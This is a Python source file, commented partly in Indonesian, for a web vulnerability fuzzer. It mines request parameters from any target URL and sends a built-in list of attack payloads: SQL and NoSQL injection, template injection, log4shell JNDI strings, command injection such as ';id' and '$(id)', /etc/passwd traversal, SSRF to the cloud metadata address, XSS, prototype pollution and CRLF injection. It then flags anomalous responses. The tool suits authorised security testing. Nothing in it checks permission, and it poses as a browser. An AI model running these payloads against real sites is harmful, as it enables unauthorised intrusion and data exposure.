#!/usr/bin/env python3
"""
yatim-unknown.py v1 — UNKNOWN bug hunter (yang belum diketahui).
Bukan signature-match 130 class, tapi perilaku: baseline cluster -> mutasi -> anomali -> triage -> belajar.

Pipeline:
  RECON (param-mine) -> BASELINE x3 (len/time/status cluster)
  -> MUTATE (grammar 48 token x param, rate-limited, threads cap 6)
  -> ANOMALY (500 / len-delta>30% / time-delta>2s / new-header / reflect-danger / error-keyword)
  -> TRIAGE (dedupe signature param+family+anomaly) -> LEARN (watchlist .yatim/unknown_patterns.json)

Safety: read-only mutasi, no drop/delete, --intrusive to enable sleep payloads.
0 anomali = valid (target stabil), bukan gagal.

Usage:
  python yatim-unknown.py --help
  python yatim-unknown.py fuzz --target https://example.com --fast --threads 5
  python yatim-unknown.py fuzz --target "https://example.com/?id=1" --intrusive --json
  python yatim-unknown.py anomaly --target https://example.com --threads 5
  python yatim-unknown.py learn --from _unknown/example.com/unknown.json
  python yatim-unknown.py watch --list
Deps: pip install requests urllib3
"""
import argparse
import concurrent.futures as cf
import hashlib
import json
import random
import re
import sys
import time
import urllib.parse as up
from datetime import datetime
from pathlib import Path

try:
    import requests
    import urllib3
    urllib3.disable_warnings()
except ImportError:
    print("ERROR: pip install requests urllib3", file=sys.stderr)
    sys.exit(1)

VERSION = "1.0.0"
ROOT = Path(__file__).resolve().parent
OUT_BASE = ROOT / "_unknown"
WATCH = ROOT / ".yatim" / "unknown_patterns.json"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36"
ERR_KEYS = ["traceback", "exception", "stack trace", "fatal error", "unhandled", "sql syntax",
            "odbc", "jdbc", "ora-", "psql", "mysqli", "nullpointer", "segmentation",
            "access violation", "out of memory", "too many", "timeout", "internal server error"]
DANGER_REFLECT = ["__proto__", "{{7*7}}", "${jndi", "<svg", "root:x:", "eyJ"]

def rel(p) -> str:
    """ZERO-LEAK: never emit absolute local paths. Relative to workspace root."""
    try:
        return Path(p).relative_to(ROOT).as_posix()
    except Exception:
        return Path(p).name

# grammar 48 token: klasik + newest probe snippet (tanpa destruktif)
GRAMMAR = [
    "'", '"', "`", "';", "' OR '1'='1", "' UNION SELECT NULL-- -", "{{7*7}}", "#{7*7}",
    "${7*7}", "<%= 7*7 %>", "${jndi:ldap://127.0.0.1:9/a}", "{{config}}",
    ";id", "|id", "$(id)", "`id`", ";sleep 3", "|sleep 3",
    "../../etc/passwd", "..%2f..%2fetc%2fpasswd", "php://filter/convert.base64-encode/resource=index",
    "http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:9/",
    "https://evil.example.com", "//evil.example.com",
    '{"__proto__":{"polluted":"yes"}}', "__proto__[polluted]=yes",
    "#__proto__polluted", "constructor[prototype][polluted]=yes",
    "%0d%0aX-Injected: 1", "${pageContext.request.getSession()}",
    "1;WAITFOR DELAY '0:0:3'--", "1' AND SLEEP(3)-- -",
    '{"$ne": null}', '{"$where":"sleep(3000)"}',
    "<img src=x onerror=alert(1)>", "jaVasCript:alert(1)",
    "A" * 512, "A" * 4096, "%00", "\\x00", "\n", "\r\n",
    "{{7*'7'}}", "${7*'7'}", "<#+7*7+>", "%27", "%22%3E%3C",
]

def log(m):
    print(f"[unknown] {m}", flush=True)

def slug(u):
    h = up.urlparse(u).netloc if "://" in u else u.split("/")[0]
    return re.sub(r"[^\w.-]", "_", h)[:60] or "target"

class Cli:
    def __init__(self, timeout=12, rate=8.0):
        self.s = requests.Session()
        self.s.verify = False
        self.s.headers.update({"User-Agent": UA, "Accept": "*/*"})
        self.timeout = timeout
        self.rate = rate
        self._last = 0.0
    def gate(self):
        gap = 1.0 / self.rate
        dt = time.time() - self._last
        if dt < gap:
            time.sleep(gap - dt)
        self._last = time.time()
    def get(self, url, params=None):
        self.gate()
        t0 = time.time()
        try:
            r = self.s.get(url, params=params, timeout=self.timeout, allow_redirects=True)
            return {"code": r.status_code, "len": len(r.content), "time": time.time() - t0,
                    "headers": dict(r.headers), "body": r.text[:12000], "url": r.url}
        except Exception as e:
            return {"code": 0, "len": 0, "time": time.time() - t0, "headers": {}, "body": "", "err": str(e)[:200], "url": url}

def mine_params(cli, target):
    base = target if "://" in target else "https://" + target
    r0 = cli.get(base)
    params = set()
    for k, _ in up.parse_qsl(up.urlparse(target).query):
        params.add(k)
    for m in re.finditer(r'name=["\']([^"\']+)["\']', r0["body"], re.I):
        params.add(m.group(1))
    if not params:
        # synthetic probe params for param-less page (header/query reflection test)
        params = {"q", "id", "search"}
    pu = up.urlparse(base)
    host_base = f"{pu.scheme}://{pu.netloc}{pu.path or '/'}"
    return host_base, sorted(params), r0

def baseline3(cli, url, pd):
    rs = [cli.get(url, params=pd) for _ in range(3)]
    rs = [r for r in rs if r["code"] != 0] or rs
    lens = sorted(r["len"] for r in rs)
    times = sorted(r["time"] for r in rs)
    codes = [r["code"] for r in rs]
    base_code = max(set(codes), key=codes.count)
    return {"len_med": lens[len(lens)//2], "time_med": times[len(times)//2],
            "code": base_code, "headers": rs[0].get("headers", {}), "n": len(rs)}

def family(token):
    t = token.lower()
    if any(k in t for k in ("select", "sleep", "waitfor", "$ne", "$where")):
        return "injection-sql/nosql"
    if any(k in t for k in ("{{", "#{", "${", "<%=", "config")):
        return "template-inject"
    if "jndi" in t:
        return "jndi-log4shell"
    if any(k in t for k in (";id", "|id", "$(id)", "sleep 3", "waitfor")):
        return "command-inject"
    if "passwd" in t or "php://filter" in t:
        return "path-traversal/lfi"
    if "169.254" in t or "127.0.0.1:9" in t:
        return "ssrf-probe"
    if "evil.example" in t:
        return "open-redirect"
    if "__proto__" in t or "constructor[prototype" in t:
        return "prototype-pollution"
    if "%0d%0a" in t:
        return "crlf-inject"
    if any(k in t for k in ("<img", "javascript:", "<svg")):
        return "xss-probe"
    if token.startswith("A" * 64):
        return "overflow-length"
    if token in ("%00", "\\x00", "\n", "\r\n"):
        return "parser-differential"
    return "generic-mutation"

def anomaly(base, r, token):
    hits = []
    if r["code"] == 500 and base["code"] != 500:
        hits.append(f"status 500 (base {base['code']})")
    if r["code"] not in (0, base["code"]) and base["code"] == 200 and r["code"] in (302, 401, 403):
        hits.append(f"status flip {base['code']}->{r['code']}")
    if base["len_med"] and abs(r["len"] - base["len_med"]) / max(1, base["len_med"]) > 0.30 and r["len"] > 100:
        hits.append(f"len delta {base['len_med']}->{r['len']}")
    if r["time"] - base["time_med"] > 2.0:
        hits.append(f"time {base['time_med']:.1f}s->{r['time']:.1f}s")
    new_h = [k for k in r.get("headers", {}) if k not in base.get("headers", {}) and k.lower().startswith("x-")]
    if new_h:
        hits.append(f"new-header {new_h[0]}")
    low = r["body"].lower()
    for k in ERR_KEYS:
        if k in low:
            hits.append(f"error-keyword '{k}'")
            break
    for d in DANGER_REFLECT:
        if d.lower() in low and d.lower() in token.lower():
            hits.append(f"reflect-danger '{d[:20]}'")
            break
    return hits

def load_watch():
    try:
        if WATCH.exists():
            d = json.loads(WATCH.read_text(encoding="utf-8"))
            if isinstance(d, list):
                return d
    except Exception:
        pass
    return []

def cmd_fuzz(args):
    target = args.target if "://" in args.target else "https://" + args.target
    fast = bool(getattr(args, "fast", True))
    intrusive = bool(getattr(args, "intrusive", False))
    tokens = list(GRAMMAR)
    if not intrusive:
        tokens = [t for t in tokens if "sleep" not in t.lower() and "waitfor" not in t.lower()]
    if fast:
        tokens = tokens[:28]
    if getattr(args, "dry", False):
        print(f"[DRY] target={target} params=? tokens={len(tokens)} threads={args.threads}")
        return 0
    cli = Cli(timeout=args.timeout, rate=8.0)
    url, params, r0 = mine_params(cli, target)
    log(f"target {target} -> {url} params={params} tokens={len(tokens)}")
    pd = {p: "1" for p in params[:4]}
    base = baseline3(cli, url, pd)
    log(f"baseline code={base['code']} len={base['len_med']} time={base['time_med']:.2f}s")
    watch = load_watch()
    if watch:
        log(f"watchlist {len(watch)} learned signatures prioritized")
    jobs = []
    for p in list(pd.keys())[:4]:
        for tok in tokens:
            jobs.append((p, tok))
    # watchlist first
    jobs.sort(key=lambda x: 0 if any(w.get("family") == family(x[1]) for w in watch) else 1)
    findings = []

    def one(job):
        p, tok = job
        q = dict(pd)
        q[p] = tok
        r = cli.get(url, params=q)
        ah = anomaly(base, r, tok)
        if ah:
            sig = hashlib.sha256(f"{p}|{family(tok)}|{ah[0][:40]}".encode()).hexdigest()[:12]
            return {"param": p, "family": family(tok), "token": tok[:80],
                    "anomaly": ah, "code": r["code"], "len": r["len"],
                    "time": round(r["time"], 2), "sig": sig,
                    "req": f"GET {url}?{up.urlencode(q)[:300]}",
                    "res_hint": r["body"][:300]}
        return None

    workers = max(1, min(6, args.threads))
    with cf.ThreadPoolExecutor(max_workers=workers) as ex:
        futs = [ex.submit(one, j) for j in jobs]
        for f in cf.as_completed(futs):
            try:
                r = f.result()
                if r:
                    findings.append(r)
                    log(f"ANOMALY {r['param']} {r['family']} :: {r['anomaly'][0][:100]}")
            except Exception:
                pass
    # dedupe by sig
    seen, uniq = set(), []
    for f in findings:
        if f["sig"] not in seen:
            seen.add(f["sig"])
            uniq.append(f)
    host = slug(target)
    outdir = OUT_BASE / host
    outdir.mkdir(parents=True, exist_ok=True)
    (outdir / "unknown.json").write_text(json.dumps(
        {"target": target, "ts": datetime.now().isoformat(timespec="seconds"),
         "base": base, "params": params, "tokens": len(tokens),
         "anomalies": uniq}, indent=2), encoding="utf-8")
    md = [f"# Unknown-hunt {target}", f"- base code={base['code']} len={base['len_med']}",
          f"- params={params} tokens={len(tokens)} anomalies={len(uniq)}", ""]
    if not uniq:
        md.append("## Result: 0 anomali — target stabil (valid, bukan gagal).")
    else:
        for u in uniq[:30]:
            md.append(f"## {u['family']} [{u['param']}]")
            md.append(f"- anomali: {'; '.join(u['anomaly'])}")
            md.append(f"- req: `{u['req'][:250]}`")
            md.append(f"- sig: `{u['sig']}`")
            md.append("")
        md.append("## Next: verifikasi manual tiap sig (2x replay) -> kalau CONFIRMED promosikan via `learn`.")
    (outdir / "report.md").write_text("\n".join(md), encoding="utf-8")
    if getattr(args, "json", False):
        print(json.dumps({"target": target, "anomalies": uniq}, indent=2))
    else:
        print(f"DONE {len(uniq)} anomalies -> {rel(outdir)}/unknown.json + report.md")
    return 0

def cmd_anomaly(args):
    # alias ringan: grammar kecil, fokus parser-differential + overflow
    args.fast = True
    args.intrusive = False
    return cmd_fuzz(args)

def cmd_learn(args):
    src = Path(args.frm)
    if not src.exists():
        print(f"not found: {rel(src)}", file=sys.stderr)
        return 2
    try:
        d = json.loads(src.read_text(encoding="utf-8"))
    except Exception as e:
        print(f"bad json: {e}", file=sys.stderr)
        return 2
    anoms = d.get("anomalies", []) if isinstance(d, dict) else []
    if not anoms:
        print("0 anomalies, nothing to learn")
        return 0
    watch = load_watch()
    have = {w.get("sig") for w in watch}
    added = 0
    for u in anoms:
        if u.get("sig") in have:
            continue
        # only learn strong signals: 500 / error-keyword / time / reflect
        a0 = (u.get("anomaly") or [""])[0]
        if any(k in a0 for k in ("status 500", "error-keyword", "time ", "reflect-danger", "len delta")):
            watch.append({"sig": u.get("sig"), "family": u.get("family"),
                          "param_type": "query", "anomaly": a0[:120],
                          "learned_from": rel(src),
                          "ts": datetime.now().isoformat(timespec="seconds")})
            added += 1
    try:
        WATCH.parent.mkdir(parents=True, exist_ok=True)
        WATCH.write_text(json.dumps(watch[-500:], indent=2), encoding="utf-8")
    except Exception as e:
        print(f"watch save fail: {e}", file=sys.stderr)
        return 1
    print(f"LEARNED {added}/{len(anoms)} -> {rel(WATCH)} (total {len(watch)})")
    print("Next fuzz akan memprioritaskan family yang dipelajari.")
    return 0

def cmd_watch(args):
    w = load_watch()
    if getattr(args, "clear", False):
        try:
            WATCH.unlink(missing_ok=True)
        except Exception:
            pass
        print("cleared")
        return 0
    print(f"WATCHLIST {len(w)} learned unknown signatures:")
    for x in w[-30:]:
        print(f"  {x.get('sig')} {x.get('family')} :: {(x.get('anomaly') or '')[:100]}")
    return 0

def _common(s):
    s.add_argument("--threads", type=int, default=5)
    s.add_argument("--timeout", type=int, default=12)
    s.add_argument("--fast", action="store_true", default=True)
    s.add_argument("--intrusive", action="store_true")
    s.add_argument("--json", action="store_true")
    s.add_argument("--dry", action="store_true")
    return s

def main():
    ap = argparse.ArgumentParser(prog="yatim-unknown.py", description="UNKNOWN bug hunter v1 (fuzz+anomali+belajar)")
    ap.add_argument("--threads", type=int, default=5)
    ap.add_argument("--timeout", type=int, default=12)
    ap.add_argument("--fast", action="store_true", default=True)
    ap.add_argument("--intrusive", action="store_true")
    ap.add_argument("--json", action="store_true")
    ap.add_argument("--dry", action="store_true")
    sub = ap.add_subparsers(dest="cmd", required=True)
    s = sub.add_parser("fuzz", help="full mutation fuzz + anomaly triage")
    s.add_argument("--target", required=True)
    _common(s)
    s.set_defaults(fn=lambda a: cmd_fuzz(a))
    s = sub.add_parser("anomaly", help="ringan: parser-differential + overflow")
    s.add_argument("--target", required=True)
    _common(s)
    s.set_defaults(fn=lambda a: cmd_anomaly(a))
    s = sub.add_parser("learn", help="promosikan anomali kuat -> watchlist")
    s.add_argument("--from", dest="frm", required=True)
    s.set_defaults(fn=lambda a: cmd_learn(a))
    s = sub.add_parser("watch", help="list/clear watchlist")
    s.add_argument("--list", action="store_true")
    s.add_argument("--clear", action="store_true")
    s.set_defaults(fn=lambda a: cmd_watch(a))
    a = ap.parse_args()
    try:
        return int(a.fn(a) or 0)
    except KeyboardInterrupt:
        return 130
    except Exception as e:
        print(f"fatal: {e}", file=sys.stderr)
        return 1

if __name__ == "__main__":
    raise SystemExit(main())
